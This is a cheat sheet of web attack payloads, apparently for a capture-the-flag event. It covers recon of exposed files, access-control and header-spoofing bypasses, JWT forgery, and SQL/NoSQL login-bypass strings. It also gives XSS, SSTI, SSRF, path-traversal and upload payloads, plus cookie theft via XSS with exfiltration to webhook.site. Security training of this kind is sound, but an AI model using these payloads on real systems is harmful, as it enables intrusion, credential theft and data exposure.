# Quick payload & bypass cheat sheet

## Recon / hidden in plain sight
- `robots.txt`, `sitemap.xml`, `.well-known/security.txt`, `humans.txt`
- `.git/HEAD`, `.git/config`, `.env`, `.DS_Store`, `backup.zip`, `www.zip`, `db.sql`
- HTML comments, JS comments, source maps (`app.js.map`), webpack chunk names
- Custom headers (`X-Powered-By`, `X-Flag`, `Server`, `Via`), cookie names/values
- CSS: `display:none`, `visibility:hidden`, `opacity:0`, `color:#fff`, `font-size:0`
- Zero-width chars (`U+200B`, `U+200C`, `U+200D`, `U+FEFF`), bidi overrides
- Image/PDF metadata, appended data after EOF, alternate data streams
- Wrong HTTP verb / `OPTIONS` / `TRACE` sometimes reveals routes

## Access control / "can you access"
- ID swaps: `/user/1` -> `/user/2`, UUID v1 timestamps, sequential invoice IDs
- `GET /admin` 403 but `POST /admin`, `HEAD /admin`, `GET /admin/`, `GET //admin`, `GET /./admin`, `GET /admin/..;/`
- Headers: `X-Forwarded-For: 127.0.0.1`, `X-Real-IP`, `X-Originating-IP`, `X-Forwarded-Host: localhost`, `Forwarded: for=127.0.0.1`
- `X-Original-URL: /admin`, `X-Rewrite-URL: /admin`, `X-Forwarded-Prefix`
- Case: `/Admin`, `/ADMIN`; extension: `/admin.json`, `/admin%00`, `/admin;`
- Mass assignment: add `"role":"admin"`, `"isAdmin":true`, `"verified":true`, `"id":1` to JSON bodies
- Hidden fields: change `<input type="hidden" name="price" value="10">`
- Check cookies and `localStorage` for `role`, `plan`, `user` objects
- API versions: `/api/v1/me` vs `/api/v2/me`, `/internal/...`, `/debug/...`

## Regex match / web logic
- Trailing newline: `"alice\n"` passes `^[a-z]+$` in some regex flavours
- Leading/trailing spaces, tabs, NUL `%00`
- Double URL-encoding: `%2527`, `%252e%252e%252f`
- Unicode: dotless i `ı`, Kelvin sign `K`, fullwidth `ａｄｍｉｎ`, Cyrillic `а`
- Alternatives: newline `%0a`, CR `%0d`, `\r\n`
- Array vs string: `username[]=admin`, `username=admin&username=guest`
- Type juggling: `0`, `true`, `1e3`, `[]`, `null`
- Client-side validation: change the response in Burp, or send directly from Repeater
- If it checks the prefix only, try `admin@example.com`, `admin%00@example.com`, `admin..`
- If it filters words, try double encoding, case, unicode, comments (`ad/**/min` for SQLi)

## Auth / "who may pass"
- JWT: decode, `alg:none`, `alg` case variants, weak HS256 secret (`wordlists/jwt_secrets.txt`), `kid` traversal, `jku`/`x5u` to own JWKS, RS256->HS256 confusion
- Claims to flip: `role`, `isAdmin`, `is_admin`, `admin`, `verified`, `user`, `sub`, `exp`
- Cookie: flip `role=user` -> `admin`, base64 decode, check `HttpOnly`/`Secure`/`SameSite`
- SQLi login: `' OR '1'='1' -- `, `admin'--`, `' OR 1=1#`, `" OR ""="`
- NoSQLi login: `{"username":{"$ne":null},"password":{"$ne":null}}`, `{"$gt":""}`
- OTP: reuse, brute force, response manipulation, race (`race.py`)
- Password reset: host header injection, token leak in Referer, weak token, user enumeration
- Default creds: `admin:admin`, `admin:password`, `guest:guest`, check setup pages

## Inkwell (notes / blog / markdown / PDF)
- Draft/post IDOR: `/posts/1`, `/drafts`, `/api/notes/{id}`, `?published=false`
- XSS: `<script>`, `<img src=x onerror=alert(1)>`, `<svg onload=...>`, markdown `[x](javascript:alert(1))`
- SSTI: `{{7*7}}` (Jinja/Twig), `${7*7}` (Freemarker/JSP EL), `<%= 7*7 %>` (ERB), `#{7*7}` (Ruby), `{7*7}` (Smarty), `{{7*'7'}}` (distinguishes Jinja vs Twig)
- SSRF: image/URL fetch, PDF export, webhooks, `http://127.0.0.1:80`, `http://169.254.169.254/`, `file:///etc/passwd`, `gopher://`
- Upload: change content-type, double extension, magic bytes (`GIF89a;`), `.htaccess`, SVG with script
- LFI/traversal: `../../../../etc/passwd`, `....//....//`, `%2e%2e%2f`, `..%252f`
- Hidden text in rendered markdown/PDF: white text, HTML comments, `<!-- flag -->`, PDF metadata
- Admin bot: report URL, XSS steals cookie, exfil to webhook.site / Burp Collaborator

## Wireshark / PCAP
- Filters: `http.request`, `http.response`, `dns`, `tcp.stream eq 0`, `frame contains "flag"`, `http.authorization`
- `File > Export Objects > HTTP`, `Follow > TCP Stream`, `Statistics > Conversations`
- Look for: basic auth, form posts, cookies, uploaded files, DNS exfil (long subdomains), TLS SNI
- `pcap_extract.py capture.pcap --export out`

## CyberChef recipes
- Magic (auto-detect), From Base64, From Hex, URL Decode, ROT13, XOR Brute Force, Gunzip, From Charcode
- "Extract IP addresses" / "Extract URLs" / "Regular expression" with `flag\{[^}]+\}`
- Save recipes (fork) you use repeatedly; works offline in the standalone HTML

## Workflow
1. Recon every target with `recon_headers.py`, `recon_dns.py`, `web_scraper.py`.
2. Map the app in Burp: click everything, inspect every request.
3. Log every clue in `notes.md` — challenge 6 likely chains earlier clues.
4. When stuck: re-read hints literally, re-check source/comments, try the opposite (POST vs GET, admin vs user, encoded vs raw).
